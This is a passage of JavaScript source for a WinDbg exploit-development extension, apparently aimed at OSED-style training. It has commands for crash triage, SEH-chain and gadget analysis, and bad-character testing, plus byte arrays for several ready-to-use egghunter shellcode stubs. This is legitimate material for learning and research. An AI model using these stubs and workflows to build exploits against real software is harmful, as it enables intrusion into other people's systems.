      executableAlternativeAvailable: strategyEvidence(null, "not scanned by triage"),
      corpusStatus: "unknown"
    };
    const recommendations = adviseExploitStrategy(evidence);
    section("EXPLOIT STRATEGY");
    const controlSource = patternOffset ? `${patternOffset.kind.toUpperCase()} pattern, offset ${patternOffset.offset}` : evidence.instructionPointerControlled.source;
    print(`CONTROL: ${ipControlled ? pointerSize === 8 ? "RIP controlled" : "EIP controlled" : "not demonstrated"} [${controlSource}]`);
    if (landingEvidence.address !== void 0) print(`Landing: ${formatAddress(landingEvidence.address, pointerSize)}`);
    print(`Access: ${stackExecutable === true ? "executable" : stackExecutable === false ? "non-executable" : "unknown"} [${evidence.landingRegionExecutable.source}]`);
    const primary = recommendations[0];
    print(`Assessment: ${primary.rationale}`);
    const stableModules = modules.filter((module) => module.aslr === "disabled" && !module.system);
    print("ROP SOURCES:");
    print(`  Non-ASLR application modules: ${stableModules.length}`);
    print("  Gadget corpus: not evaluated");
    print("  ROP feasibility: unknown");
    const next = [...new Set(recommendations.flatMap((item) => item.nextCommands))].slice(0, 3);
    if (next.length > 0) {
      print("NEXT:");
      for (const command2 of next) {
        const invocation = command2 === "memory" && landingEvidence.address !== void 0 ? `memory(${formatAddress(landingEvidence.address, pointerSize)})` : `${command2}()`;
        print(`  dx @$osed().${invocation}`);
      }
    }
    return { evidence, recommendations };
  }
  function createTriageCommand() {
    return {
      name: "triage",
      description: "Fast crash triage for exploit-development workflows. The MODULE SCORE table lists every attacker-controlled (ASLR-disabled) module, since those tie at the top score and are all equally worth using; only the ASLR-enabled tail is capped so hardened targets stay bounded.",
      usage: "dx @$osed().triage(patternLength?, badchars?, module?, stackBytes?)",
      examples: ["dx @$osed().triage()", 'dx @$osed().triage(10000, "00 0A 0D", "vulnserver")'],
      schema: {
        patternLength: { type: "number", min: 256, max: 1e5, default: 1e4 },
        badchars: { type: "array", elementType: "number", default: [0, 10, 13] },
        module: { type: "string" },
        stackBytes: { type: "number", min: 128, max: 4096, default: 1024 }
      },
      execute(options) {
        var _a, _b, _c, _d, _e, _f, _g, _h, _i;
        const pointerSize = getPointerSize();
        const regs = readRegisters(pointerSize);
        const patternLength = options.patternLength;
        const stackBytesToRead = options.stackBytes;
        const badchars = ((_a = options.badchars) != null ? _a : [0, 10, 13]).map((v) => v & 255);
        const moduleFilter = options.module;
        const patternOffset = findOffset(regs.ip, patternLength);
        const seh = readSehPreview(pointerSize);
        const landingEvidence = landing(regs.sp, stackBytesToRead);
        const stackBytes = landingEvidence.bytes.length > 0 ? Uint8Array.from(landingEvidence.bytes) : void 0;
        const shellcode = landingCandidateAddresses(landingEvidence);
        const badcharStats = quickBadcharScan(stackBytes, badchars);
        const controlledRun = stackBytes ? repeatedByteRunAtStart(stackBytes) : void 0;
        const modules = selectTriageModules(
          listModulesWithMitigations(moduleFilter).map((module) => ({
            module: module.name,
            score: scoreModule(module),
            aslr: module.aslr,
            nxcompat: module.nxcompat,
            safeseh: module.safeseh,
            system: module.system
          }))
        );
        const gadgets = scanGadgets(pointerSize, moduleFilter);
        const ipBackedByModule = regs.ip !== void 0 ? findModuleByAddress(regs.ip) !== void 0 : void 0;
        const eipControlled = isInstructionPointerControlled({
          patternMatched: patternOffset !== void 0,
          ip: regs.ip,
          ipBackedByModule,
          exceptionCode: regs.exceptionCode
        }) ? "yes" : "no";
        const badSp = stackBytes ? "no" : "yes";
        const stackProt = regs.sp !== void 0 ? queryStackProtection(regs.sp, pointerSize) : void 0;
        section("CONTROL");
        print(`${pointerSize === 8 ? "RIP" : "EIP"} controlled: ${eipControlled}`);
        print(`Offset: ${patternOffset ? patternOffset.offset : "n/a"}`);
        print(`Pattern: ${patternOffset ? patternOffset.kind : "n/a"}`);
        section("SEH");
        if (pointerSize === 8) {
          print("Not applicable: classic SEH overwrite workflow is x86-only.");
        } else {
          print(`Overwritten: ${seh.overwritten}`);
          print(`Next SEH: ${seh.next !== void 0 ? formatAddress(seh.next, 4) : "n/a"}`);
          print(`Handler: ${seh.handler !== void 0 ? formatAddress(seh.handler, 4) : "n/a"}`);
          if (seh.warning) print(`Status: ${seh.warning}`);
        }
        section("STACK");
        print(`${(_b = regs.spName) != null ? _b : "SP"}: ${regs.sp !== void 0 ? formatAddress(regs.sp, pointerSize) : "n/a"}`);
        print(`Bad stack pointer: ${badSp}`);
        const stackPattern = landingEvidence.patternEvidence;
        print(`SP pattern observation: ${(stackPattern == null ? void 0 : stackPattern.matched) ? `${(_c = stackPattern.patternFamily) == null ? void 0 : _c.toUpperCase()} (${stackPattern.matchLength} sampled bytes)` : stackBytes ? "none" : "unknown"}`);
        if (stackProt) {
          print(`Stack protect: ${stackProt.name}`);
          print(`DEP enforced: ${stackProt.depEnforced ? "yes" : "no"}`);
        } else {
          print("Stack protect: unknown");
          print("DEP enforced: unknown");
        }
        if (shellcode.length > 0) {
          print("Shellcode candidates:");
          for (const candidate of shellcode) {
            print(`  ${formatAddress(candidate, pointerSize)}`);
          }
        } else {
          print("Shellcode candidates: none");
        }
        if (controlledRun && regs.sp !== void 0) {
          const start = regs.sp + BigInt(controlledRun.start);
          const end = regs.sp + BigInt(controlledRun.end - 1);
          const mismatch = controlledRun.end < stackBytes.length ? stackBytes[controlledRun.end] : void 0;
          section("CONTROLLED STACK");
          print(`${(_d = regs.spName) != null ? _d : "SP"}: ${formatAddress(regs.sp, pointerSize)}`);
          print(`Pattern: ${formatHexByte(controlledRun.byte)}`);
          print(`Contiguous bytes: ${controlledRun.end - controlledRun.start}`);
          print(`Usable DWORDs: ${Math.floor((controlledRun.end - controlledRun.start) / 4)}`);
          print(`End: ${formatAddress(end, pointerSize)}`);
          print(`First mismatch: ${mismatch === void 0 ? "scan limit reached" : `${formatAddress(start + BigInt(controlledRun.end), pointerSize)} (${formatHexByte(mismatch)})`}`);
          print("Assessment: Large contiguous repeated-byte region at SP; suitable candidate for stack-resident ROP data, not proof of provenance.");
        }
        section("GADGETS");
        print(pointerSize === 8 ? "JMP RSP:" : "JMP ESP:");
        for (const line of gadgets.jmp) print(`  ${line}`);
        print(pointerSize === 8 ? "CALL RSP:" : "CALL ESP:");
        for (const line of gadgets.call) print(`  ${line}`);
        if (pointerSize === 4) {
          print("POP POP RET:");
          for (const line of gadgets.ppr) print(`  ${line}`);
        }
        print("Stack pivots:");
        for (const line of gadgets.pivots) print(`  ${line}`);
        section("CONTEXT");
        print(`Exception code: ${regs.exceptionCode !== void 0 ? formatAddress(regs.exceptionCode, 4) : "n/a"}`);
        print(`${(_e = regs.ipName) != null ? _e : "IP"}: ${regs.ip !== void 0 ? formatAddress(regs.ip, pointerSize) : "n/a"}`);
        section("MODULE SCORE");
        table(
          [
            { key: "module", header: "Module", width: 20 },
            { key: "score", header: "Score", width: 5 },
            { key: "aslr", header: "ASLR", width: 4 },
            { key: "nxcompat", header: "NX", width: 3 },
            { key: "safeseh", header: "SafeSEH", width: 8 }
          ],
          modules.map((item) => ({
            module: moduleLabel(item.module),
            score: `${item.score}`,
            aslr: item.aslr === "disabled" ? "Off" : item.aslr === "enabled" ? "On" : "?",
            nxcompat: item.nxcompat === "disabled" ? "Off" : item.nxcompat === "enabled" ? "On" : "?",
            safeseh: item.safeseh === "disabled" ? "Off" : item.safeseh === "enabled" ? "On" : "?"
          }))
        );
        section("BYTE OBSERVATIONS");
        table(
          [
            { key: "byte", header: "Byte", width: 8 },
            { key: "count", header: "Occurrences", width: 11 },
            { key: "first", header: "FirstOff", width: 8 }
          ],
          badcharStats.map((entry) => ({
            byte: formatHexByte(entry.byte),
            count: `${entry.count}`,
            first: entry.first !== void 0 ? `${entry.first}` : "n/a"
          }))
        );
        print("No bad characters confirmed by this scan; compare transmitted and received bytes.");
        const warnings = [];
        warnings.push(...(_g = (_f = landingEvidence.memory) == null ? void 0 : _f.warnings) != null ? _g : []);
        if (landingEvidence.address === void 0) warnings.push(landingEvidence.recommendation);
        else if (landingEvidence.observations.some((item) => item.kind === "bytes_inaccessible")) warnings.push("Stack read failed: landing bytes are inaccessible.");
        else if (landingEvidence.observations.some((item) => item.kind === "bytes_truncated")) warnings.push("Stack read was truncated before the requested length.");
        if (seh.warning) warnings.push(seh.warning);
        const strategy = renderStrategyAssessment(pointerSize, eipControlled === "yes", landingEvidence, (_h = stackProt == null ? void 0 : stackProt.executable) != null ? _h : null, (_i = stackProt == null ? void 0 : stackProt.depEnforced) != null ? _i : null, modules, patternOffset);
        const findings = [
          {
            control: {
              ipControlled: eipControlled === "yes",
              offset: patternOffset == null ? void 0 : patternOffset.offset,
              pattern: patternOffset == null ? void 0 : patternOffset.kind,
              ip: regs.ip,
              ipName: regs.ipName
            },
            seh,
            stack: {
              sp: regs.sp,
              spName: regs.spName,
              badPointer: badSp === "yes",
              shellcodeCandidates: shellcode,
              landing: landingEvidence,
              controlledRun: controlledRun && regs.sp !== void 0 ? {
                start: regs.sp + BigInt(controlledRun.start),
                end: regs.sp + BigInt(controlledRun.end - 1),
                length: controlledRun.end - controlledRun.start,
                byte: controlledRun.byte,
                firstMismatch: controlledRun.end < stackBytes.length ? regs.sp + BigInt(controlledRun.end) : void 0
              } : void 0,
              stackExecutable: stackProt ? stackProt.executable : void 0
            },
            gadgets,
            modules,
            badchars: badcharStats,
            exception: regs.exceptionCode,
            strategy
          }
        ];
        return {
          command: "triage",
          args: options,
          success: true,
          findings,
          warnings,
          errors: []
        };
      }
    };
  }

  // src/commands/badchars.ts
  function result(command2, args, findings, warnings = []) {
    return { command: command2, args, success: true, findings, warnings, errors: [] };
  }
  function renderTestCoverage(expected, exclude, compared) {
    const coverage = summarizeBadcharTest(exclude, expected, compared);
    info(`Candidate space: ${coverage.candidateCount} bytes (0x00-0xFF)`);
    info(`Excluded from this test: ${coverage.excluded.length}; tested in this run: ${coverage.testedCount}; survived: ${coverage.survivedCount}; corrupted: ${coverage.corrupted.length}; untested in this run: ${coverage.untestedInThisTest.length}.`);
    for (const byte of coverage.excluded) {
      print(`${formatHexByte(byte)}: EXCLUDED FROM THIS TEST \u2014 caller-provided exclusion; historical status is not inferred.`);
    }
    if (coverage.untestedInThisTest.length > 0) {
      warn(`This run stopped after ${coverage.testedCount} of ${expected.length} sent bytes; ${coverage.untestedInThisTest.length} sent byte(s) were not evaluated in this run (${formatHexByte(coverage.untestedInThisTest[0])}-${formatHexByte(coverage.untestedInThisTest[coverage.untestedInThisTest.length - 1])}).`);
    }
    return coverage;
  }
  function readLargestWindow(start, maxLength) {
    let low = 1;
    let high = maxLength;
    let best;
    while (low <= high) {
      const mid = low + Math.floor((high - low) / 2);
      const chunk = tryReadMemory(start, mid);
      if (chunk) {
        best = chunk;
        low = mid + 1;
      } else {
        high = mid - 1;
      }
    }
    return best;
  }
  function createBadcharsCommand() {
    return {
      name: "badchars",
      description: "Identify bad characters from a memory byte sequence.",
      usage: "dx @$osed().badchars(address, exclude?)",
      examples: [
        "dx @$osed().badchars(0x00B8F900)",
        'dx @$osed().badchars("00B8F900", "00 0A 0D")'
      ],
      schema: {
        address: { type: ["number", "string"], required: true },
        exclude: { type: "array", elementType: "number", default: [] }
      },
      execute(options) {
        var _a;
        const address = normalizeAddress(options.address);
        const normalizedExclude = normalizeByteArray((_a = options.exclude) != null ? _a : []);
        const expected = expectedBytes(normalizedExclude.values);
        const observed = readMemory(address, expected.length + 64);
        const compared = compareBadchars(observed, expected);
        const pointerSize = getPointerSize();
        section("Bad Character Analysis");
        info(`Start address: ${formatAddress(address, pointerSize)}`);
        if (normalizedExclude.values.length > 0) {
          info(`Known excludes: ${normalizedExclude.values.map((v) => formatHexByte(v)).join(" ")}`);
        }
        if (compared.badChars.length > 0) {
          warn(`Bad characters found: ${compared.badChars.map((v) => formatHexByte(v)).join(" ")}`);
        } else if (compared.expectedConsumed >= expected.length) {
          info("All expected bytes survived \u2014 no bad characters detected.");
        } else {
          info("No bad characters detected in the tested range.");
        }
        const coverage = renderTestCoverage(expected, normalizedExclude.values, compared);
        const allExclude = [.../* @__PURE__ */ new Set([...normalizedExclude.values, ...compared.badChars])].sort((a, b) => a - b);
        info(
          `Copy-ready exclude list: ${allExclude.map((v) => v.toString(16).toUpperCase().padStart(2, "0")).join(" ") || "(none)"}`
        );
        whyItMatters("Accurate badchar profiling prevents payload corruption before shellcode staging.");
        const warnings = normalizedExclude.warning ? [normalizedExclude.warning] : [];
        return result(
          "badchars",
          __spreadProps(__spreadValues({}, options), {
            exclude: normalizedExclude.values
          }),
          [
            {
              badChars: compared.badChars,
              survivorCount: compared.survivorCount,
              expectedConsumed: compared.expectedConsumed,
              mismatches: compared.mismatches,
              exclude: normalizedExclude.values,
              allExclude,
              coverage
            }
          ],
          warnings
        );
      }
    };
  }
  function createBadcharArrayCommand() {
    return {
      name: "badchar_array",
      description: "Generate a bad-character test byte array (0x00-0xFF minus excludes) in paste-ready forms.",
      usage: "dx @$osed().badchar_array(exclude?)",
      examples: ["dx @$osed().badchar_array()", 'dx @$osed().badchar_array("00 0A 0D")'],
      schema: {
        exclude: { type: "array", elementType: "number", default: [] }
      },
      execute(options) {
        var _a;
        const normalizedExclude = normalizeByteArray((_a = options.exclude) != null ? _a : []);
        const expected = expectedBytes(normalizedExclude.values);
        const python = formatByteArray(expected, "python");
        const c = formatByteArray(expected, "c");
        const hex4 = formatByteArray(expected, "hex");
        section("Bad Character Test Array");
        info(`Bytes: ${expected.length} (excluded ${normalizedExclude.values.length})`);
        print(`Python: ${python}`);
        print(`C:      ${c}`);
        print(`Hex:    ${hex4}`);
        whyItMatters("Send this array to the target, then use badchar_find to locate it in memory and see which bytes were mangled.");
        const warnings = normalizedExclude.warning ? [normalizedExclude.warning] : [];
        return result(
          "badchar_array",
          __spreadProps(__spreadValues({}, options), { exclude: normalizedExclude.values }),
          [{ count: expected.length, exclude: normalizedExclude.values, bytes: expected, formats: { python, c, hex: hex4 } }],
          warnings
        );
      }
    };
  }
  function createBadcharFindCommand() {
    return {
      name: "badchar_find",
      description: "Locate a sent bad-character array in memory (near an address or the stack pointer) and report the first corrupted byte.",
      usage: "dx @$osed().badchar_find(address?, exclude?, windowBytes?, minRun?)",
      examples: ["dx @$osed().badchar_find()", 'dx @$osed().badchar_find("0012F800", "00 0A 0D")'],
      schema: {
        address: { type: ["number", "string"] },
        exclude: { type: "array", elementType: "number", default: [] },
        windowBytes: { type: "number", min: 256, max: 16384, default: 2048 },
        minRun: { type: "number", min: 4, max: 64, default: 8 }
      },
      execute(options) {
        var _a, _b;
        const pointerSize = getPointerSize();
        const normalizedExclude = normalizeByteArray((_a = options.exclude) != null ? _a : []);
        const expected = expectedBytes(normalizedExclude.values);
        const windowBytes = options.windowBytes;
        const minRun = options.minRun;
        let anchor;
        let anchorLabel = "n/a";
        if (options.address !== void 0) {
          anchor = normalizeAddress(options.address);
          anchorLabel = formatAddress(anchor, pointerSize);
        } else {
          const regs = readRegisters(pointerSize);
          anchor = regs.sp;
          anchorLabel = regs.sp !== void 0 ? `${(_b = regs.spName) != null ? _b : "sp"} ${formatAddress(regs.sp, pointerSize)}` : "n/a";
        }
        section("Bad Character Locate");
        if (anchor === void 0) {
          warn("No anchor address available (stack pointer unreadable). Provide an explicit address.");
          return result("badchar_find", options, [{ located: false }], ["No anchor address available."]);
        }
        info(`Anchor: ${anchorLabel}`);
        info(`Window: ${windowBytes} bytes, expecting a ${expected.length}-byte array.`);
        let window = tryReadMemory(anchor, windowBytes);
        const warnings = normalizedExclude.warning ? [normalizedExclude.warning] : [];
        if (!window) {
          window = readLargestWindow(anchor, windowBytes);
          if (window) {
            warnings.push(`Anchor range was only partially readable; scanned ${window.length} byte(s).`);
          }
        }
        if (!window) {
          warn("Anchor memory was not readable.");
          return result("badchar_find", options, [{ located: false }], ["Anchor memory was not readable."]);
        }
        if (window.length < windowBytes) {
          warn(`Anchor range was only partially readable; scanned ${window.length} byte(s).`);
        }
        const located = locateExpectedArray(window, expected, minRun);
        if (!located) {
          warn(`Test array not found within ${windowBytes} bytes of the anchor (min run ${minRun}).`);
          return result("badchar_find", options, [{ located: false }], warnings.length > 0 ? warnings : ["Test array not found near anchor."]);
        }
        const landing2 = anchor + BigInt(located.offset);
        const observed = window.slice(located.offset);
        const compared = compareBadchars(observed, expected);
        info(`Located at ${formatAddress(landing2, pointerSize)} (anchor + 0x${located.offset.toString(16).toUpperCase()}).`);
        info(`Matched ${located.matchedRun} survivor bytes starting at expected index ${located.expectedStart}.`);
        if (compared.badChars.length > 0) {
          warn(`Bad characters found: ${compared.badChars.map((v) => formatHexByte(v)).join(" ")}`);
        } else if (compared.expectedConsumed >= expected.length) {
          info("All expected bytes survived \u2014 no bad characters detected.");
        } else {
          info("No bad characters detected in the tested range.");
        }
        const coverage = renderTestCoverage(expected, normalizedExclude.values, compared);
        const allExclude = [.../* @__PURE__ */ new Set([...normalizedExclude.values, ...compared.badChars])].sort((a, b) => a - b);
        info(
          `Copy-ready exclude list: ${allExclude.map((v) => v.toString(16).toUpperCase().padStart(2, "0")).join(" ") || "(none)"}`
        );
        return result(
          "badchar_find",
          __spreadProps(__spreadValues({}, options), { exclude: normalizedExclude.values }),
          [
            {
              located: true,
              landingAddress: landing2,
              anchorOffset: located.offset,
              expectedStart: located.expectedStart,
              matchedRun: located.matchedRun,
              badChars: compared.badChars,
              survivorCount: compared.survivorCount,
              expectedConsumed: compared.expectedConsumed,
              mismatches: compared.mismatches,
              allExclude,
              exclude: normalizedExclude.values,
              coverage
            }
          ],
          warnings
        );
      }
    };
  }

  // src/commands/egghunter.ts
  var SYSCALL_TABLE = {
    win7: 2,
    win10: 457
  };
  var NTACCESS_X86 = [
    102,
    129,
    202,
    255,
    15,
    // or dx, 0x0fff
    66,
    // inc edx
    82,
    // push edx
    184,
    201,
    1,
    0,
    0,
    // mov eax, 0x1C9
    205,
    46,
    // int 0x2e
    60,
    5,
    // cmp al, 0x5
    90,
    // pop edx
    116,
    237,
    // je short (back to or dx)
    184,
    84,
    48,
    48,
    87,
    // mov eax, <TAG>
    139,
    250,
    // mov edi, edx
    175,
    // scasd
    117,
    232,
    // jne short (back to inc edx)
    175,
    // scasd
    117,
    229,
    // jne short (back to inc edx)
    255,
    231
    // jmp edi
  ];
  var NTACCESS_WOW64 = [
    102,
    129,
    201,
    255,
    15,
    // or cx, 0x0fff
    65,
    // inc ecx
    81,
    // push ecx
    184,
    201,
    1,
    0,
    0,
    // mov eax, 0x1C9
    205,
    46,
    // int 0x2e
    60,
    5,
    // cmp al, 0x5
    89,
    // pop ecx
    116,
    237,
    // je short (back to or cx)
    184,
    84,
    48,
    48,
    87,
    // mov eax, <TAG>
    139,
    249,
    // mov edi, ecx
    175,
    // scasd
    117,
    232,
    // jne short (back to inc ecx)
    175,
    // scasd
    117,
    229,
    // jne short (back to inc ecx)
    255,
    231
    // jmp edi
  ];
  var NTDISPLAY_X86 = [
    102,
    129,
    202,
    255,
    15,
    // or dx, 0x0fff
    66,
    // inc edx
    82,
    // push edx
    106,
    67,
    // push 0x43  (NtDisplayString syscall)
    88,
    // pop eax
    205,
    46,
    // int 0x2e
    60,
    5,
    // cmp al, 0x5
    90,
    // pop edx
    116,
    239,
    // je short (back to or dx)
    184,
    84,
    48,
    48,
    87,
    // mov eax, <TAG>
    139,
    250,
    // mov edi, edx
    175,
    // scasd
    117,
    234,
    // jne short (back to inc edx)
    175,
    // scasd
    117,
    231,
    // jne short (back to inc edx)
    255,
    231
    // jmp edi
  ];
  var NTDISPLAY_WOW64 = [
    102,
    129,
    201,
    255,
    15,
    // or cx, 0x0fff
    65,
    // inc ecx
    81,
    // push ecx
    106,
    67,
    // push 0x43  (NtDisplayString syscall)
    88,
    // pop eax
    205,
    46,
    // int 0x2e
    60,
    5,
    // cmp al, 0x5
    89,
    // pop ecx
    116,
    239,
    // je short (back to or cx)
    184,
    84,
    48,
    48,
    87,
    // mov eax, <TAG>
    139,
    249,
    // mov edi, ecx
    175,
    // scasd
    117,
    234,
    // jne short (back to inc ecx)
    175,
    // scasd
    117,
    231,
    // jne short (back to inc ecx)
    255,
    231
    // jmp edi
  ];
  var TAG_OFFSET_NTDISPLAY = 18;
  var TAG_OFFSET_NTDISPLAY_WOW64 = 18;
  var SYSCALL_OFFSET_NTDISPLAY = 8;
  var SYSCALL_OFFSET_NTDISPLAY_WOW64 = 8;
  var NTDISPLAY_SYSCALL = {
    win7: 67,
    win10: 67
  };
  var SEH_EGGHUNTER = [
    // jmp short install_seh
    235,
    23,
    // handler (offset 0x02, 23 bytes)
    139,
    76,
    36,
    12,
    // mov ecx, [esp+0x0C]      (ContextRecord)
    139,
    68,
    36,
    8,
    // mov eax, [esp+0x08]      (EstablisherFrame)
    139,
    64,
    4,
    // mov eax, [eax+0x04]      (handler address)
    131,
    192,
    43,
    // add eax, 0x2B            (scan_loop = handler+43)
    137,
    129,
    184,
    0,
    0,
    0,
    // mov [ecx+0xB8], eax     (set Eip = scan_loop)
    49,
    192,
    // xor eax, eax             (EXCEPTION_CONTINUE_EXECUTION)
    195,
    // ret
    // install_seh (offset 0x19)
    49,
    210,
    // xor edx, edx
    232,
    0,
    0,
    0,
    0,
    // call $+5
    94,
    // pop esi                  (esi = addr of this pop)
    131,
    238,
    30,
    // sub esi, 0x1E            (esi = handler addr)
    86,
    // push esi                 (handler)
    100,
    255,
    50,
    // push dword ptr fs:[edx]  (old SEH)
    100,
    137,
    34,
    // mov dword ptr fs:[edx], esp
    49,
    255,
    // xor edi, edi             (scan from 0)
    // scan_loop (offset 0x2D) — handler resumes here (next page)
    102,
    129,
    207,
    255,
    15,
    // or di, 0x0FFF
    // next_addr (offset 0x32) — jnz resumes here (next dword)
    71,
    // inc edi
    184,
    84,
    48,
    48,
    87,
    // mov eax, <TAG>           (tag at offset 0x34)
    175,
    // scasd
    117,
    247,
    // jnz next_addr            (0x32)
    175,
    // scasd
    117,
    244,
    // jnz next_addr            (0x32)
    // found — restore old SEH and jump
    100,
    143,
    2,
    // pop dword ptr fs:[edx]
    131,
    196,
    4,
    // add esp, 0x04
    255,
    231
    // jmp edi
  ];
  var TAG_OFFSET_NTACCESS = 20;
  var TAG_OFFSET_NTACCESS_WOW64 = 20;
  var TAG_OFFSET_SEH = 52;
  var SYSCALL_OFFSET_NTACCESS = 8;
  var SYSCALL_OFFSET_NTACCESS_WOW64 = 8;
  function uniqueBytes(values) {
    const seen = /* @__PURE__ */ new Set();
    for (const v of values != null ? values : []) {
      if (Number.isInteger(v) && v >= 0 && v <= 255) seen.add(v & 255);
    }
    return [...seen].sort((a, b) => a - b);
  }
  function checkBadchars(bytes, label, badSet) {
    const hits = [];
    for (let i = 0; i < bytes.length; i++) {
      if (badSet.has(bytes[i])) {
        hits.push(`byte 0x${bytes[i].toString(16).toUpperCase().padStart(2, "0")} at offset ${i} in ${label}`);
      }
    }
    return hits;
  }
  function tagBytes(tag) {
    return tag.padEnd(4, "X").slice(0, 4).split("").map((c) => c.charCodeAt(0));
  }
  function dwordLE(val) {
    return [val & 255, val >> 8 & 255, val >> 16 & 255, val >> 24 & 255];
  }
  function buildEgghunter(options) {
    var _a;
    const tag = tagBytes(options.tag);
    const badSet = new Set(uniqueBytes(options.badchars));
    let template;
    let tagOffset;
    let syscallOffset = null;
    let label;
    let syscallSize = 4;
    if (options.mode === "seh") {
      template = [...SEH_EGGHUNTER];
      tagOffset = TAG_OFFSET_SEH;
      label = "seh egghunter";
    } else if (options.mode === "ntdisplay") {
      if (options.wow64) {
        template = [...NTDISPLAY_WOW64];
        tagOffset = TAG_OFFSET_NTDISPLAY_WOW64;
        syscallOffset = SYSCALL_OFFSET_NTDISPLAY_WOW64;
        label = "ntdisplay wow64 egghunter";
      } else {
        template = [...NTDISPLAY_X86];
        tagOffset = TAG_OFFSET_NTDISPLAY;
        syscallOffset = SYSCALL_OFFSET_NTDISPLAY;
        label = "ntdisplay egghunter";
      }
      syscallSize = 1;
    } else if (options.wow64) {
      template = [...NTACCESS_WOW64];
      tagOffset = TAG_OFFSET_NTACCESS_WOW64;
      syscallOffset = SYSCALL_OFFSET_NTACCESS_WOW64;
      label = "ntaccess wow64 egghunter";
    } else {
      template = [...NTACCESS_X86];
      tagOffset = TAG_OFFSET_NTACCESS;
      syscallOffset = SYSCALL_OFFSET_NTACCESS;
      label = "ntaccess egghunter";
    }
    template.splice(tagOffset, 4, ...tag);
    let syscallUsed = null;
    if (syscallOffset !== null) {
      const defaultSyscall = options.mode === "ntdisplay" ? NTDISPLAY_SYSCALL[options.os] : SYSCALL_TABLE[options.os];
      const sysnum = (_a = options.syscall) != null ? _a : defaultSyscall;
      if (syscallSize === 1) {
        if (sysnum < 1 || sysnum > 127) {
        }
        template.splice(syscallOffset, 1, sysnum & 255);
      } else {
        template.splice(syscallOffset, 4, ...dwordLE(sysnum));
      }
      syscallUsed = sysnum;
    }
    const badcharHits3 = checkBadchars(template, label, badSet);
    return { bytes: template, size: template.length, badcharHits: badcharHits3, syscallUsed };
  }
  function bytesToHex(bytes) {
    return bytes.map((v) => v.toString(16).toUpperCase().padStart(2, "0")).join("");
  }
  function bytesToPython(bytes) {
    return `b"${bytes.map((v) => `\\x${v.toString(16).padStart(2, "0")}`).join("")}"`;
  }
  function createEgghunterCommand() {
    return {
      name: "egghunter",
      description: "Generate NtAccess/SEH egghunter stubs with badchar checking.",
      usage: "dx @$osed().egghunter(tag?, mode?, wow64?, badchars?, os?, syscall?)",
      examples: [
        'dx @$osed().egghunter("W00T")',
        'dx @$osed().egghunter("W00T", "ntaccess", false, "", "win7")',
        'dx @$osed().egghunter("W00T", "ntdisplay")',
        'dx @$osed().egghunter("W00T", "ntdisplay", false, "00 0A 0D")',
        'dx @$osed().egghunter("B33F", "seh")',
        'dx @$osed().egghunter("W00T", "ntaccess", true)',
        'dx @$osed().egghunter("W00T", "ntaccess", false, "00 0A 0D")',
        'dx @$osed().egghunter("W00T", "ntaccess", false, "", "win10", 0x1c9)'
      ],
      schema: {
        tag: { type: "string", default: "W00T" },
        mode: { type: "string", enum: ["ntaccess", "ntdisplay", "seh"], default: "ntaccess" },
        wow64: { type: "boolean", default: false },
        badchars: { type: "array", default: [] },
        os: { type: "string", enum: ["win7", "win10"], default: "win10" },
        syscall: { type: "number", default: null }
      },
      execute(options) {
        var _a, _b, _c, _d, _e, _f;
        const opts = {
          tag: (_a = options.tag) != null ? _a : "W00T",
          mode: (_b = options.mode) != null ? _b : "ntaccess",
          wow64: (_c = options.wow64) != null ? _c : false,
          badchars: (_d = options.badchars) != null ? _d : [],
          os: (_e = options.os) != null ? _e : "win10",
          syscall: (_f = options.syscall) != null ? _f : null
        };
        const result3 = buildEgghunter(opts);
        section("Egghunter");
        const sysLabel = result3.syscallUsed !== null ? ` | Syscall: 0x${result3.syscallUsed.toString(16).toUpperCase()} (${opts.os})` : "";
        info(`Tag: ${opts.tag} | Mode: ${opts.mode}${opts.wow64 ? " (WoW64)" : ""} | Size: ${result3.size} bytes${sysLabel}`);
        print(bytesToHex(result3.bytes));
        print(bytesToPython(result3.bytes));
        if (result3.badcharHits.length > 0) {
          for (const hit of result3.badcharHits) {
            warn(`Badchar: ${hit}`);
          }
        }
        return {
          command: "egghunter",
          args: options,
          success: result3.badcharHits.length === 0,
          findings: [result3],
          warnings: result3.badcharHits,
          errors: []
        };
      }
    };
  }

  // src/commands/seh.ts
  function shortModuleName(name) {
    var _a;
    return (_a = name.replace(/\//g, "\\").split("\\").pop()) != null ? _a : name;
  }
  function formatEspDelta(node, esp) {
    if (esp === void 0) return "unknown";
    const delta = node - esp;
    const sign = delta < BigInt(0) ? "-" : "+";
    const magnitude = delta < BigInt(0) ? -delta : delta;
    return `${sign}0x${magnitude.toString(16).toUpperCase()}`;
  }
  function triStateFlag(value) {
    return value === null ? "unknown" : value ? "yes" : "no";
  }
  function createSehCommand() {
    return {
      name: "seh",
      description: "Walk current thread SEH chain.",
      usage: "dx @$osed().seh.visualize()",
      examples: ["dx @$osed().seh.visualize()"],
      schema: {},
      execute(options) {
        var _a, _b;
        const pointerSize = getPointerSize();
        if (pointerSize !== 4) {
          return {
            command: "seh",
            args: options,
            success: false,
            findings: [],
            warnings: ["SEH chain walking is x86-focused in v1."],
            errors: ["Current pointer size is not x86."]
          };
        }
        const teb = resolveTeb32Address(host.currentThread);
        if (teb === void 0) {
          throw new Error("Current thread TEB is unavailable.");
        }
        const rows = [];
        const findings = [];
        const walk = walkSehRecords(teb);
        const records = walk.records;
        const esp = readRegisters(4).sp;
        for (const [depth, { node, next, handler }] of records.entries()) {
          const module = findModuleByAddress(handler);
          const executable = memoryRegion(handler).executable;
          const brokenNext = depth === records.length - 1 && walk.warning !== void 0;
          const end = next === BigInt(4294967295);
          const integrity = brokenNext ? "BROKEN NEXT" : !module || executable === false ? "BAD HANDLER" : end ? "END" : "OK";
          const candidate = Boolean(
            module && executable === true && module.safeseh === "disabled" && module.aslr === "disabled"
          );
          const assessment = candidate ? "CANDIDATE" : !module || executable === false ? "INVALID" : module.safeseh === "enabled" ? "PROTECTED" : module.aslr === "enabled" ? "ASLR" : "REVIEW";
          const moduleName = module ? shortModuleName(module.name) : "<unmapped>";
          const target = module ? `${moduleName}+0x${(handler - module.base).toString(16).toUpperCase()}` : "<unmapped>";
          rows.push({
            depth: `${depth}`,
            node: formatAddress(node, 4),
            next: end ? "END" : formatAddress(next, 4),
            handler: formatAddress(handler, 4),
            target,
            safeseh: module ? module.safeseh : "unknown",
            aslr: module ? module.aslr : "unknown",
            executable: triStateFlag(executable),
            espDelta: formatEspDelta(node, esp),
            integrity,
            assessment
          });
          findings.push({
            depth,
            node,
            next,
            handler,
            module: moduleName,
            moduleOffset: module ? handler - module.base : void 0,
            espDelta: esp === void 0 ? void 0 : node - esp,
            executable,
